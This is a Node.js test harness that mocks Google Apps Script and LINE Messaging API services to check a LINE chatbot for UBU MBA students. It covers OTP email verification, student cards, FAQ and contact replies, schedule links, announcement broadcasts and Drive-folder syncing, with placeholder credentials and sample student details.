// Runs gas/Code.gs in Node with in-memory mocks of the Apps Script services and
// walks the main flows: setup → status → OTP → verify → conflicts → webhook replies.
const fs = require('fs');
const path = require('path');
const vm = require('vm');
const crypto = require('crypto');
const assert = require('assert');

const props = {};
const cache = {};
const sent = { mails: [], line: [] };
const files = {};
const reads = { n: 0, verify: 0 };
const quoted = []; // values written with a leading ' (stored as plain text, like Google Sheets)
const cell = c => (typeof c === 'string' && c[0] === "'") ? (quoted.push(c), c.slice(1)) : c;
let fileSeq = 0;

// แถว Announcements แบบเดิม [วันที่, หัวข้อ, รายละเอียด, ลิงก์, รูป, แสดง, ...] → แทรกช่องติ๊กผู้รับ 2 ช่องก่อน "แสดง"
const A = r => { const o = r.slice(); o.splice(5, 0, '', ''); return o; };
// methods the code calls only for looks (fonts, borders, widths…) → chainable no-ops
const loose = obj => { const p = new Proxy(obj, { get: (t, k) => (k in t || typeof k !== 'string' || k[0] === '_' || ['toJSON', 'then', 'inspect'].includes(k)) ? t[k] : () => p }); return p; };
const a1 = s => { const m = String(s).replace(/^.*!/, '').match(/^([A-Z]+)(\d+)(?::([A-Z]+)(\d+))?$/); const col = c => c.split('').reduce((n, ch) => n * 26 + ch.charCodeAt(0) - 64, 0); if (!m) return [1, 1, 1, 1]; const r = +m[2], c = col(m[1]); return [r, c, m[4] ? +m[4] - r + 1 : 1, m[3] ? col(m[3]) - c + 1 : 1]; };
function makeSheet(name, book) {
  const data = [];
  const width = () => Math.max(0, ...data.map(r => r.length));
  const pad = () => data.map(r => { const o = r.slice(); while (o.length < width()) o.push(''); return o; });
  const range = (row, col, nr, nc) => loose({
    setFormula(f) { // like Sheets: a formula naming a tab that does not exist yet stays #REF!
      String(f).replace(/([A-Za-z_][A-Za-z0-9_]*)!/g, (m, n) => { if (book && !book.getSheetByName(n)) (book._refErr = book._refErr || []).push(name + ': ' + n); return m; });
      return this.setValues([[f]]);
    }, setFormulas(f) { return this.setValues(f); },
    setValues(v) { v.forEach((r, i) => r.forEach((c, j) => { while (data.length < row + i) data.push([]); data[row - 1 + i][col - 1 + j] = cell(c); })); return this; },
    getValues() { const p = pad(); return Array.from({ length: nr }, (_, i) => Array.from({ length: nc }, (_, j) => ((p[row - 1 + i] || [])[col - 1 + j] ?? ''))); },
    setFontWeight() { return this; }, setBackground() { return this; }, setFontColor() { return this; },
    setNumberFormat() { return this; }, setDataValidation() { return this; }, insertCheckboxes() { return this; }, getRow() { return row; },
    setValue(v) { return this.setValues([[v]]); }, getDisplayValue() { return String(this.getValues()[0][0] ?? ''); },
    setNote(n) { (book && (book._notes = book._notes || {}))[name + '!' + row + ':' + col] = n; return this; },
  });
  return loose({
    _data: data, getName: () => name, getParent: () => book,
    setName(n) { if (book) { delete book._sheets[name]; book._sheets[n] = this; } name = n; return this; },
    copyTo(target) { const c = target.insertSheet('Copy of ' + name); data.forEach(r => c._data.push(r.slice())); return c; },
    deleteRow(i) { data.splice(i - 1, 1); },
    insertColumnsBefore(c, n) { data.forEach(r => { while (r.length < c - 1) r.push(''); r.splice(c - 1, 0, ...Array(n).fill('')); }); },
    deleteColumn(c) { data.forEach(r => { if (r.length >= c) r.splice(c - 1, 1); }); },
    getDataRange: () => { reads.n++; return { getValues: () => pad().map(r => r.slice()) }; },
    getRange: (a, b, c, d) => { const r = typeof a === 'string' ? range(...a1(a)) : range(a, b, c || 1, d || 1); if (typeof a === 'string') r._a1 = a; return r; },
    getMaxRows: () => 1000, getMaxColumns: () => 26, _hidden: false, hideSheet() { this._hidden = true; return this; },
    appendRow(r) { data.push(r.map(cell)); },
    getLastRow: () => data.length, getLastColumn: () => width(),
    setFrozenRows() {}, setColumnWidth() {}, deleteRows(s, n) { data.splice(s - 1, n); },
    clearContents() { data.length = 0; return this; },
    protect() { const pr = { _unprot: [], setDescription() { return pr; }, setWarningOnly(w) { pr._warn = w; return pr; }, setUnprotectedRanges(r) { pr._unprot = r.map(x => x._a1); return pr; } }; this._protection = pr; return pr; },
    _charts: [], getCharts() { return this._charts.slice(); }, removeChart(c) { this._charts.splice(this._charts.indexOf(c), 1); }, insertChart(c) { this._charts.push(c); },
    newChart() { const o = {}; const b = new Proxy({}, { get: (t, k) => k === 'build' ? () => o : (...a) => { if (k === 'setOption') o[a[0]] = a[1]; else o[k] = a; return b; } }); return b; },
  });
}
function makeBook(id, map) {
  const book = loose({
    _sheets: map, _name: '', getId: () => id, rename(n) { book._name = n; }, getUrl: () => 'https://docs.google.com/spreadsheets/d/' + id + '/edit',
    getSheetByName: n => map[n] || null,
    insertSheet: n => (map[n] = makeSheet(n, book)),
    getSheets: () => Object.values(map),
    deleteSheet(sh) { // like Sheets: the last visible tab cannot be deleted
      if (!Object.values(map).some(x => x !== sh && !x._hidden)) throw new Error('Cannot remove all visible sheets');
      delete map[sh.getName()];
    },
  });
  return book;
}
const sheets = {};
const spreadsheet = makeBook('SHEET1', sheets);
const books = { SHEET1: spreadsheet };

let verifyAs = { sub: 'U_alice', name: 'Alice' };
const ctx = {
  console, Date, Math, JSON, RegExp, String, Number, Object, Array, Error, isNaN, parseInt, encodeURIComponent,
  PropertiesService: { getScriptProperties: () => ({ getProperty: k => props[k] ?? null, setProperty: (k, v) => { props[k] = String(v); } }) },
  CacheService: { getScriptCache: () => ({ get: k => cache[k] ?? null, put: (k, v) => { cache[k] = v; }, remove: k => { delete cache[k]; } }) },
  LockService: { getScriptLock: () => ({ waitLock() {}, tryLock: () => true, releaseLock() {} }) },
  SpreadsheetApp: {
    openById: id => { if (!books[id]) throw new Error('no spreadsheet ' + id); return books[id]; }, getActiveSpreadsheet: () => spreadsheet,
    create: name => { const id = 'SHEET' + (Object.keys(books).length + 1); const b = makeBook(id, {}); b._name = name; b.insertSheet('Sheet1'); return (books[id] = b); },
    newDataValidation: () => loose({ requireValueInList() { return this; }, build() { return {}; } }),
    BorderStyle: { SOLID: 'SOLID' }, WrapStrategy: { CLIP: 'CLIP', WRAP: 'WRAP' },
    flush() {},
    getUi: () => { throw new Error('no ui'); },
  },
  DriveApp: {
    Access: { ANYONE: 'ANYONE', ANYONE_WITH_LINK: 'ANYONE_WITH_LINK', DOMAIN_WITH_LINK: 'DOMAIN_WITH_LINK', PRIVATE: 'PRIVATE' }, Permission: { VIEW: 'VIEW' },
    createFolder: () => ({ getId: () => 'FOLDER1', setSharing() {}, createFile: blob => { const id = 'F' + (++fileSeq); files[id] = blob; return { getId: () => id, setSharing() {} }; } }),
    getFolderById: () => ({ createFile: blob => { const id = 'F' + (++fileSeq); files[id] = blob; return { getId: () => id, setSharing() {} }; } }),
    getFileById: id => { if (!files[id]) throw new Error('nofile'); return { setTrashed() { delete files[id]; }, getBlob: () => files[id] }; },
  },
  MailApp: { sendEmail: o => sent.mails.push(o), getRemainingDailyQuota: () => 100 },
  UrlFetchApp: {
    fetch(url, opts) {
      if (url.includes('sheets.googleapis.com')) {
        (sent.sheetsApi = sent.sheetsApi || []).push({ url, auth: opts.headers.Authorization, body: JSON.parse(opts.payload) });
        return { getResponseCode: () => sent.sheetsApiFail ? 403 : 200, getContentText: () => sent.sheetsApiFail ? '{"error":"disabled"}' : '{}' };
      }
      if (url.includes('oauth2/v2.1/verify')) {
        reads.verify++;
        if (opts.payload.id_token === 'jwt-exp') return { getResponseCode: () => 200, getContentText: () => JSON.stringify({ ...verifyAs, exp: Math.floor(Date.now() / 1000) + 3600 }) };
        const ok = opts.payload.id_token === 'good';
        return { getResponseCode: () => ok ? 200 : 400, getContentText: () => JSON.stringify(ok ? verifyAs : { error: 'invalid' }) };
      }
      if (url.includes('oauth2/v3/token')) {
        sent.tokenReqs = (sent.tokenReqs || 0) + 1;
        const good = opts.payload.client_secret === '0123456789abcdef0123456789abcdef' && opts.payload.client_id === '2012960292';
        return { getResponseCode: () => good ? 200 : 400, getContentText: () => good ? '{"access_token":"STATELESS","expires_in":900}' : '{"error":"invalid_client"}' };
      }
      if (url.includes('/bot/info')) return { getResponseCode: () => opts.headers.Authorization === 'Bearer tok' || opts.headers.Authorization === 'Bearer STATELESS' ? 200 : 401, getContentText: () => '{"displayName":"UBS MBA"}' };
      if (url.includes('/bot/info')) return { getResponseCode: () => 200, getContentText: () => '{"displayName":"UBS MBA"}' };
      if (url.includes('/v2/bot/profile/')) return { getResponseCode: () => 200, getContentText: () => JSON.stringify({ displayName: 'Staff ' + url.split('/').pop().slice(2) }) };
      if (url.includes('/insight/followers')) return { getResponseCode: () => 200, getContentText: () => '{"status":"ready","followers":120,"targetedReaches":100,"blocks":4}' };
      if (url.includes('api-data.line.me')) { const bytes = [0xFF, 0xD8, 0xFF, 0xE0, 1, 2, 3]; return { getResponseCode: () => 200, getContentText: () => '', getBlob: () => ({ getBytes: () => bytes, getContentType: () => 'image/jpeg' }) }; }
      if (url.includes('/v2/bot/audienceGroup')) {
        const m = String(opts.method || 'post').toLowerCase(), body = opts.payload ? JSON.parse(opts.payload) : null;
        (sent.aud = sent.aud || []).push({ url, method: m, body });
        if (m === 'put' && body.audienceGroupId === 999) return { getResponseCode: () => 400, getContentText: () => '{"message":"AUDIENCE_GROUP_NOT_FOUND"}' };
        if (m === 'post') return { getResponseCode: () => 202, getContentText: () => JSON.stringify({ audienceGroupId: 5000 + sent.aud.length, type: 'UPLOAD', created: Math.floor(Date.now() / 1000) }) };
        return { getResponseCode: () => 202, getContentText: () => '{}' };
      }
      if (url.endsWith('/quota')) return { getResponseCode: () => 200, getContentText: () => '{"type":"limited","value":300}' };
      if (url.endsWith('/quota/consumption')) return { getResponseCode: () => 200, getContentText: () => '{"totalUsage":12}' };
      sent.line.push({ url, body: JSON.parse(opts.payload), auth: opts.headers && opts.headers.Authorization, method: opts.method });
      { // same rule as LINE: one carousel may not mix bubble sizes (400)
        const msgs = (JSON.parse(opts.payload).messages || []);
        const bad = msgs.find(m => m.type === 'flex' && m.contents && m.contents.type === 'carousel' && new Set(m.contents.contents.map(x => x.size || 'mega')).size > 1);
        if (bad) { sent.line.pop(); sent.rejected = (sent.rejected || 0) + 1; return { getResponseCode: () => 400, getContentText: () => '{"message":"A message (messages[0]) in the request body is invalid","details":[{"message":"not allowed to mix different bubble size in a carousel","property":"contents"}]}' }; }
      }
      return { getResponseCode: () => 200, getContentText: () => '{}' };
    },
  },
  Utilities: {
    DigestAlgorithm: { SHA_256: 'sha256' }, Charset: { UTF_8: 'utf8' },
    computeDigest: (alg, s) => Array.from(crypto.createHash('sha256').update(s, 'utf8').digest()).map(b => (b > 127 ? b - 256 : b)),
    getUuid: () => crypto.randomUUID(),
    sleep() {},
    parseDate: (s, tz, p) => new Date(s + 'T00:00:00+07:00'),
    formatDate: (d, tz, p) => {
      const t = new Date(d.getTime() + 7 * 3600e3).toISOString();
      return p.replace('yyyy', t.slice(0, 4)).replace('MM', t.slice(5, 7)).replace('dd', t.slice(8, 10)).replace('HH', t.slice(11, 13)).replace('mm', t.slice(14, 16)).replace('ss', t.slice(17, 19)).replace('d MMM', t.slice(8, 10) + ' ' + t.slice(5, 7));
    },
    base64Decode: s => Array.from(Buffer.from(s, 'base64')),
    base64Encode: b => Buffer.from(b).toString('base64'),
    newBlob: (bytes, type, name) => ({ getBytes: () => bytes, getContentType: () => type, getName: () => name }),
  },
  ContentService: { MimeType: { JSON: 'json' }, createTextOutput: s => ({ setMimeType() { return { body: JSON.parse(s) }; } }) },
  ScriptApp: { getService: () => ({ getUrl: () => 'https://script.google.com/macros/s/TEST/exec' }), getOAuthToken: () => 'GTOKEN' },
  Logger: { log() {} },
};
vm.createContext(ctx);
vm.runInContext(fs.readFileSync(path.join(__dirname, '../gas/Code.gs'), 'utf8') + '\n;this.__x={setup,doPost,doGet,getConfig_,readRows_};this.LEGACY_CONSENT_FOR_TEST=LEGACY_CONSENT;this.announcementMessages_=announcementMessages_;', ctx);
const G = ctx.__x;

// tests edit sheet data directly, like staff do in the UI → fire onEdit first (as Sheets would)
const api = (action, data = {}, token = 'good') => { ctx.onEdit(); return G.doPost({ postData: { contents: JSON.stringify({ action, idToken: token, ...data }) }, parameter: {} }).body; };
const hook = (events, key) => { ctx.onEdit(); return G.doPost({ postData: { contents: JSON.stringify({ destination: 'x', events }) }, parameter: { key } }).body; };
const textEv = (text, user = 'U_alice') => ({ type: 'message', replyToken: 'rt', source: { type: 'user', userId: user }, message: { type: 'text', text } });
const lastReply = () => sent.line[sent.line.length - 1].body;
const photo = 'data:image/jpeg;base64,' + Buffer.concat([Buffer.from([0xFF, 0xD8, 0xFF, 0xE0]), Buffer.from('fakejpeg')]).toString('base64');
const profile = { nameTh: 'สมหญิง ใจดี', nameEn: 'Somying Jaidee', studentId: '6612345678', program: 'MBA โลจิสติกส์', cohort: '25', phone: '081-234-5678', consent: true };
const codeFromMail = () => /: (\d{6})$/.exec(sent.mails[sent.mails.length - 1].subject)[1];
let n = 0; const ok = (c, m) => { assert.ok(c, m); n++; };
const truthy = v => v === true || /^(true|1|yes|ใช่|แสดง)$/i.test(String(v));

// setup + config
G.setup();
props.CHANNEL_ACCESS_TOKEN = 'tok'; props.LOGIN_CHANNEL_ID = '123';
ok(sheets.Students && sheets.FAQ && sheets.Config, 'tabs created');
ok(props.WEBHOOK_KEY && props.OTP_SALT && props.PHOTO_FOLDER_ID, 'props created');
const cfgSheet = sheets.Config;
const setCfg = (k, v) => { const r = cfgSheet._data.findIndex(x => x[0] === k); cfgSheet._data[r][1] = v; };
setCfg('LIFF_URL', 'https://liff.line.me/1-abc'); setCfg('LOGO_URL', 'https://example.github.io/assets/ubs-logo.png');
setCfg('SCHEDULE_URL', 'https://www.canva.com/design/x/view'); setCfg('DOCUMENTS_URL', 'https://drive.google.com/drive/folders/x');

// auth
ok(api('status', {}, 'bad').error === 'auth', 'bad token rejected');
let r = api('status');
ok(r.ok && r.state === 'new' && r.domains[0] === 'ubu.ac.th' && r.programs.length === 2, 'status new (2 programs)');

// email domain
ok(api('requestOtp', { email: 'a@gmail.com' }).error === 'email_domain', 'gmail rejected');
ok(api('requestOtp', { email: 'a@ubu.ac.th.evil.com' }).error === 'email_domain', 'suffix trick rejected');
ok(api('requestOtp', { email: 'a@std.ubu.ac.th' }).error === 'email_domain', 'subdomain rejected');
r = api('requestOtp', { email: ' Somying.J@UBU.ac.th ' });
ok(r.ok && r.email === 'somying.j@ubu.ac.th' && sent.mails.length === 1, 'otp sent');
ok(api('requestOtp', { email: 'somying.j@ubu.ac.th' }).error === 'cooldown', 'cooldown');
const code = codeFromMail();

// verify
ok(api('verifyOtp', { email: 'somying.j@ubu.ac.th', code: '000000', profile, photo }).error === 'otp_wrong', 'wrong code');
ok(api('verifyOtp', { email: 'somying.j@ubu.ac.th', code, profile: { ...profile, consent: false }, photo }).error === 'consent', 'consent required');
ok(api('verifyOtp', { email: 'somying.j@ubu.ac.th', code, profile: { ...profile, studentId: '12ab' }, photo }).error === 'student_id', 'bad sid');
ok(api('verifyOtp', { email: 'somying.j@ubu.ac.th', code, profile }).error === 'photo', 'photo required');
r = api('verifyOtp', { email: 'somying.j@ubu.ac.th', code, profile, photo });
ok(r.ok && r.state === 'verified' && /^MBA\d\d-0001$/.test(r.card.cardNo) && r.card.photo.startsWith('data:image/jpeg'), 'verified + card');
ok(sent.line.some(x => x.url.endsWith('/push') && x.body.to === 'U_alice' && x.body.messages[0].type === 'flex'), 'card pushed');
const rows = G.readRows_('Students');
ok(rows.length === 1 && rows[0].status === 'ยืนยันแล้ว' && rows[0].student_id === '6612345678' && rows[0].phone === '0812345678', 'row saved');
ok(api('verifyOtp', { email: 'somying.j@ubu.ac.th', code, profile, photo }).error === 'otp_expired', 'otp single use');
r = api('status');
ok(r.state === 'verified' && r.card.nameTh === 'สมหญิง ใจดี' && r.card.programCode === 'MBA LOGISTICS', 'status verified');

// second LINE account trying same student id / email
verifyAs = { sub: 'U_bob', name: 'Bob' };
ok(api('requestOtp', { email: 'somying.j@ubu.ac.th' }).error === 'email_taken', 'email taken by other LINE');
api('requestOtp', { email: 'bob@ubu.ac.th' });
ok(api('verifyOtp', { email: 'bob@ubu.ac.th', code: codeFromMail(), profile, photo }).error === 'sid_taken', 'student id taken');

// re-verify (edit) keeps card number, replaces photo
verifyAs = { sub: 'U_alice', name: 'Alice' };
delete cache['otp:U_alice'];
api('requestOtp', { email: 'somying.j@ubu.ac.th' });
r = api('verifyOtp', { email: 'somying.j@ubu.ac.th', code: codeFromMail(), profile: { ...profile, cohort: '26' }, photo });
ok(r.ok && /-0001$/.test(r.card.cardNo) && r.card.cohort === '26' && Object.keys(files).length === 1, 'edit keeps card no, old photo trashed');
ok(G.readRows_('Students').length === 1, 'no duplicate row');

// revoke
sheets.Students._data[1][1] = 'ระงับ';
ok(api('status').state === 'revoked', 'revoked state');
sheets.Students._data[1][1] = 'ยืนยันแล้ว';

// webhook
ok(hook([textEv('คำถามที่พบบ่อย')], 'wrong').ok === false, 'webhook key enforced');
const before = sent.line.length;
hook([textEv('คำถามที่พบบ่อย')], props.WEBHOOK_KEY);
let m = lastReply().messages[0];
ok(sent.line.length === before + 1 && m.type === 'flex' && m.contents.type === 'carousel', 'faq carousel');
const firstQ = m.contents.contents[0].body.contents[0].action;
ok(firstQ.type === 'postback' && firstQ.label.length <= 20, 'faq postback label <= 20');
hook([{ type: 'postback', replyToken: 'rt', source: { type: 'user', userId: 'U_alice' }, postback: { data: firstQ.data } }], props.WEBHOOK_KEY);
ok(lastReply().messages[0].contents.body.contents[0].text === 'ยืนยันตัวตนนักศึกษาทำอย่างไร', 'faq answer by postback');
hook([textEv('ไม่ได้รับรหัสเลยค่ะ')], props.WEBHOOK_KEY);
ok(lastReply().messages[0].contents.body.contents[0].text === 'ไม่ได้รับรหัสยืนยันทางอีเมล', 'faq keyword match');
hook([textEv('ขอแผนที่มหาลัยหน่อย')], props.WEBHOOK_KEY);
{ const b = lastReply().messages[0].contents;
  ok(b.hero && b.hero.url.endsWith('ubu_map_3d.jpg') && b.hero.action.uri === b.hero.url && b.footer.contents[0].action.uri === b.hero.url, 'image link faq → hero image + full-size button'); }
hook([textEv('ใช้ gmail ได้ไหม')], props.WEBHOOK_KEY);
ok(!lastReply().messages[0].contents.hero, 'non-image faq has no hero');
hook([textEv('ค่าเทอมเท่าไหร่')], props.WEBHOOK_KEY);
ok(lastReply().messages[0].type === 'text' && lastReply().messages[0].quickReply, 'hidden faq not answered → fallback');
const c2 = sent.line.length; hook([textEv('สวัสดีครับ')], props.WEBHOOK_KEY);
ok(sent.line.length === c2, 'fallback only once per 6h');
hook([textEv('ติดต่อเรา')], props.WEBHOOK_KEY);
ok(lastReply().messages[0].type === 'text', 'contact placeholder when empty');
setCfg('OFFICE_PHONE', '045-353-000'); setCfg('OFFICE_PLACE', 'อาคารคณะบริหารศาสตร์');
sheets.Contacts._data[1] = ['คุณเอ', 'เจ้าหน้าที่ MBA', '0812345678', 'mba.admin', '', true];
hook([textEv('ติดต่อเรา')], props.WEBHOOK_KEY);
m = lastReply().messages[0];
ok(m.contents.type === 'carousel' && m.contents.contents.length === 2, 'contact carousel');
ok(new Set(m.contents.contents.map(x => x.size)).size === 1 && !sent.rejected, 'office + staff cards: one bubble size (LINE rejects mixed sizes)');
ok(JSON.stringify(m).includes('tel:045353000') && JSON.stringify(m).includes('https://line.me/ti/p/~mba.admin'), 'tel + line links');
sheets.Contacts._data[1][2] = 875438027; // ชีตตัดเลข 0 นำหน้า
hook([textEv('ติดต่อเรา')], props.WEBHOOK_KEY);
m = JSON.stringify(lastReply().messages[0]);
ok(m.includes('tel:0875438027') && m.includes('โทร 0875438027'), 'phone stored as number gets leading 0 back');
sheets.Contacts._data[1][2] = '0812345678';
hook([textEv('ตารางเรียน')], props.WEBHOOK_KEY);
ok(lastReply().messages[0].contents.footer.contents[0].action.uri.includes('canva.com/design/x'), 'schedule fallback link');
sheets.Programs._data[1][2] = 'https://www.canva.com/design/REGULAR/view';
sheets.Programs._data[2][2] = 'https://www.canva.com/design/LOGI/view';
hook([textEv('ตารางเรียน')], props.WEBHOOK_KEY);
m = lastReply().messages[0];
ok(m.contents.footer.contents[0].action.uri.includes('LOGI') && m.altText === 'ตารางเรียน MBA LOGISTICS', 'verified logistics student gets own schedule');
hook([textEv('ตารางเรียน', 'U_new')], props.WEBHOOK_KEY);
m = lastReply().messages[0];
ok(m.contents.type === 'bubble' && m.contents.footer.contents[0].action.uri === 'https://liff.line.me/1-abc' && !JSON.stringify(m).includes('canva.com'), 'unverified: schedule locked → verify prompt');
hook([textEv('เอกสาร')], props.WEBHOOK_KEY);
ok(lastReply().messages[0].contents.footer.contents[0].action.uri.includes('drive.google.com'), 'documents link');
hook([textEv('ประกาศคณะฯ')], props.WEBHOOK_KEY);
ok(lastReply().messages[0].text === 'ยังไม่มีประกาศใหม่ในขณะนี้', 'no news');
sheets.Announcements._data.push(A(['2026-12-01', 'ปฐมนิเทศ MBA', 'รายละเอียด', 'https://x.y/1', '', true]));
hook([textEv('ประกาศคณะฯ')], props.WEBHOOK_KEY);
ok(lastReply().messages[0].contents.type === 'bubble', 'news bubble');
hook([textEv('บัตรนักศึกษา')], props.WEBHOOK_KEY);
ok(lastReply().messages[0].altText.includes('สมหญิง') && JSON.stringify(lastReply()).includes('บัตรประจำตัวนักศึกษา MBA LOGISTICS'), 'card via chat shows program');
hook([textEv('บัตรนักศึกษา', 'U_new')], props.WEBHOOK_KEY);
ok(lastReply().messages[0].contents.footer.contents[0].action.uri === 'https://liff.line.me/1-abc', 'verify link for new user');

// Flex sanity: no empty text, labels within limits, all uris https/tel/mailto
const walk = (o, f) => { if (o && typeof o === 'object') { f(o); Object.values(o).forEach(v => walk(v, f)); } };
sent.line.forEach(x => walk(x.body, o => {
  if (o.type === 'text' && 'text' in o) ok(String(o.text).length > 0, 'non-empty text');
  if (o.type === 'uri') ok(/^(https:|tel:|mailto:)/.test(o.uri) && o.label.length <= 40, 'uri ok ' + o.uri);
}));
// --- stateless token from channel secret + auto webhook registration ---
delete props.CHANNEL_ACCESS_TOKEN;
props.CHANNEL_SECRET = '0123456789abcdef0123456789abcdef'; props.MESSAGING_CHANNEL_ID = '2012960292';
for (const k in cache) delete cache[k];
ok(ctx.accessToken_() === 'STATELESS' && ctx.accessToken_() === 'STATELESS' && sent.tokenReqs === 1, 'stateless token issued once then cached');
ok(/เชื่อม LINE Messaging API ได้/.test(ctx.checkSetup()), 'checkSetup ok with channel secret');
// secret pasted into CHANNEL_ACCESS_TOKEN by mistake still works
delete props.CHANNEL_SECRET; props.CHANNEL_ACCESS_TOKEN = '0123456789abcdef0123456789abcdef';
for (const k in cache) delete cache[k];
ok(ctx.accessToken_() === 'STATELESS', '32-hex secret in CHANNEL_ACCESS_TOKEN treated as secret');
const beforeWh = sent.line.length;
ctx.registerWebhook();
const put = sent.line.slice(beforeWh).find(x => x.url.endsWith('/webhook/endpoint'));
ok(put && put.method === 'put' && put.body.endpoint.endsWith('?key=' + props.WEBHOOK_KEY) && put.auth === 'Bearer STATELESS', 'registerWebhook PUTs endpoint with key');
// --- push announcement from sheet menu ---
{
  const alerts = []; let answer = 'YES';
  const ui = { ButtonSet: { YES_NO_CANCEL: 'ync' }, Button: { YES: 'YES', NO: 'NO', CANCEL: 'CANCEL', CLOSE: 'CLOSE' },
    alert: (...a) => { alerts.push(a.join(' | ')); return a.length > 2 ? answer : 'OK'; } };
  const ann = sheets.Announcements;
  let active = { sheet: ann, row: 2 };
  ctx.SpreadsheetApp.getUi = () => ui;
  ctx.SpreadsheetApp.getActiveSheet = () => active.sheet;
  ann.getActiveRange = () => ({ getRow: () => active.row });
  const annRow = ann._data.findIndex(r => r[1] === 'ปฐมนิเทศ MBA') + 1;
  active.row = annRow;
  let before = sent.line.length;
  ctx.sendAnnouncementForSelectedRow();
  let call = sent.line.slice(before);
  ok(call.length === 1 && call[0].url.endsWith('/broadcast') && call[0].body.messages[0].altText.startsWith('📢 ปฐมนิเทศ MBA'), 'broadcast announcement');
  const sentCol = ann._data[0].indexOf('ส่งเข้า LINE เมื่อ');
  ok(sentCol >= 0 && /เพื่อนทุกคน/.test(ann._data[annRow - 1][sentCol]), 'sent timestamp written');
  answer = 'NO'; before = sent.line.length;
  ctx.sendAnnouncementForSelectedRow();
  call = sent.line.slice(before);
  ok(call.length === 1 && call[0].url.endsWith('/multicast') && call[0].body.to.length >= 1 && /เคยส่งแล้ว/.test(alerts[alerts.length - 2]), 'multicast to verified students + resend warning');
  answer = 'CANCEL'; before = sent.line.length;
  ctx.sendAnnouncementForSelectedRow();
  ok(sent.line.length === before, 'cancel sends nothing');
  active = { sheet: sheets.Students, row: 2 };
  before = sent.line.length;
  ctx.sendAnnouncementForSelectedRow();
  ok(sent.line.length === before && /Announcements/.test(alerts[alerts.length - 1]), 'wrong tab refuses');
}
// --- auto-send when "แสดง" is ticked ---
{
  const ann = sheets.Announcements;
  const toasts = [];
  const ev = (row, col) => ({ range: { getSheet: () => ann, getRow: () => row, getColumn: () => col, getNumRows: () => 1, getNumColumns: () => 1 }, source: { toast: m => toasts.push(m) } });
  ann._data.push(A(['2026-12-03', 'ประกาศใหม่ทดสอบ', 'รายละเอียด', '', '', false]));
  const r = ann._data.length;
  let before = sent.line.length;
  ctx.onAnnouncementEdit(ev(r, 2));
  ok(sent.line.length === before, 'title edit without tick sends nothing');
  ann._data[r - 1][7] = true;
  ctx.onAnnouncementEdit(ev(r, 8));
  let call = sent.line.slice(before);
  ok(call.length === 1 && call[0].url.endsWith('/broadcast') && /ประกาศใหม่ทดสอบ/.test(toasts[toasts.length - 1]), 'tick แสดง → broadcast + toast');
  before = sent.line.length;
  ctx.onAnnouncementEdit(ev(r, 8));
  ok(sent.line.length === before, 'already sent → not sent twice');
  ann._data.push(A(['2026-12-03', '', '', '', '', true]));
  before = sent.line.length;
  ctx.onAnnouncementEdit(ev(ann._data.length, 8));
  ok(sent.line.length === before, 'tick without title sends nothing');
  ann._data[ann._data.length - 1][1] = 'หัวข้อมาทีหลัง';
  ctx.onAnnouncementEdit(ev(ann._data.length, 2));
  ok(sent.line.length === before + 1, 'title typed after tick → sent');
  sheets.Config._data.push(['AUTO_ANNOUNCE_TO', 'นักศึกษา', '']);
  ann._data.push(A(['2026-12-04', 'เฉพาะนักศึกษา', '', '', '', true]));
  before = sent.line.length;
  ctx.onAnnouncementEdit(ev(ann._data.length, 8));
  ok(sent.line.slice(before)[0].url.endsWith('/multicast'), 'AUTO_ANNOUNCE_TO=นักศึกษา → multicast');
  sheets.Config._data[sheets.Config._data.length - 1][1] = 'ปิด';
  ann._data.push(A(['2026-12-05', 'ปิดอยู่', '', '', '', true]));
  before = sent.line.length;
  ctx.onAnnouncementEdit(ev(ann._data.length, 8));
  ok(sent.line.length === before, 'AUTO_ANNOUNCE_TO=ปิด → nothing');
  ctx.onAnnouncementEdit({ range: { getSheet: () => sheets.FAQ, getRow: () => 2, getColumn: () => 6, getNumRows: () => 1, getNumColumns: () => 1 } });
  ok(sent.line.length === before, 'other tabs ignored');
}
// --- announcements synced from a Drive folder (NEWS_URL) ---
{
  const ann = sheets.Announcements;
  const mk = (id, name, created) => ({ getId: () => id, getName: () => name, getDateCreated: () => new Date(created), getDescription: () => '', getUrl: () => 'https://drive.google.com/file/d/' + id + '/view', isTrashed: () => false });
  const iter = a => { let i = 0; return { hasNext: () => i < a.length, next: () => a[i++] }; };
  let newsFiles = [mk('FILE_A', 'ประกาศ มอบ. ปฏิทินการศึกษา ปีการศึกษา 2569.pdf', '2026-12-17T04:11:08Z')];
  const subFiles = [mk('FILE_S', 'ประกาศย่อย.png', '2026-12-10T00:00:00Z')];
  const origGet = ctx.DriveApp.getFolderById;
  ctx.DriveApp.getFolderById = id => id === 'NEWSFOLDER1234'
    ? { getFiles: () => iter(newsFiles), getFolders: () => iter([{ getFiles: () => iter(subFiles), getFolders: () => iter([]) }]) }
    : origGet(id);
  const triggers = [];
  ctx.ScriptApp.getProjectTriggers = () => triggers.slice();
  ctx.ScriptApp.deleteTrigger = t => triggers.splice(triggers.indexOf(t), 1);
  ctx.ScriptApp.newTrigger = fn => ({ timeBased: () => ({ everyMinutes: m => ({ create: () => { const t = { getHandlerFunction: () => fn, m }; triggers.push(t); return t; } }) }) });
  for (const k in cache) delete cache[k];
  // no Drive folder in NEWS_URL → nothing happens
  setCfg('NEWS_URL', 'https://www.facebook.com/ubs');
  const rows0 = ann._data.length;
  hook([textEv('ประกาศคณะฯ')], props.WEBHOOK_KEY);
  ok(ann._data.length === rows0, 'non-Drive NEWS_URL → no sync');
  // Drive folder: blank checkbox rows (FALSE) are reused, not appended after
  setCfg('NEWS_URL', 'https://drive.google.com/drive/folders/NEWSFOLDER1234?usp=drive_link');
  ann._data.push(A(['', '', '', '', '', false]), A(['', '', '', '', '', false]));
  const freeRow = ann._data.length - 1;
  for (const k in cache) delete cache[k];
  let before = sent.line.length;
  hook([textEv('ประกาศคณะฯ')], props.WEBHOOK_KEY);
  const srcCol = ann._data[0].indexOf('ที่มา (ไฟล์ Drive)');
  const synced = ann._data.filter(r => /^Drive:/.test(r[srcCol] || ''));
  ok(srcCol > 0 && synced.length === 2, 'tap ประกาศคณะฯ syncs folder + subfolder files');
  ok(ann._data[freeRow - 1][srcCol] === 'Drive:FILE_S' && ann._data[freeRow][srcCol] === 'Drive:FILE_A', 'synced rows fill blank checkbox rows, oldest first');
  ok(ann._data[freeRow][1] === 'ประกาศ มอบ. ปฏิทินการศึกษา ปีการศึกษา 2569' && ann._data[freeRow][7] === true, 'title = file name without .pdf, ticked');
  const reply = JSON.stringify(sent.line.slice(before));
  ok(sent.line.slice(before).every(x => x.url.endsWith('/reply')) && reply.includes('ปฏิทินการศึกษา') && reply.includes('drive.google.com/file/d/FILE_A'), 'reply shows synced file with read-more link, no push');
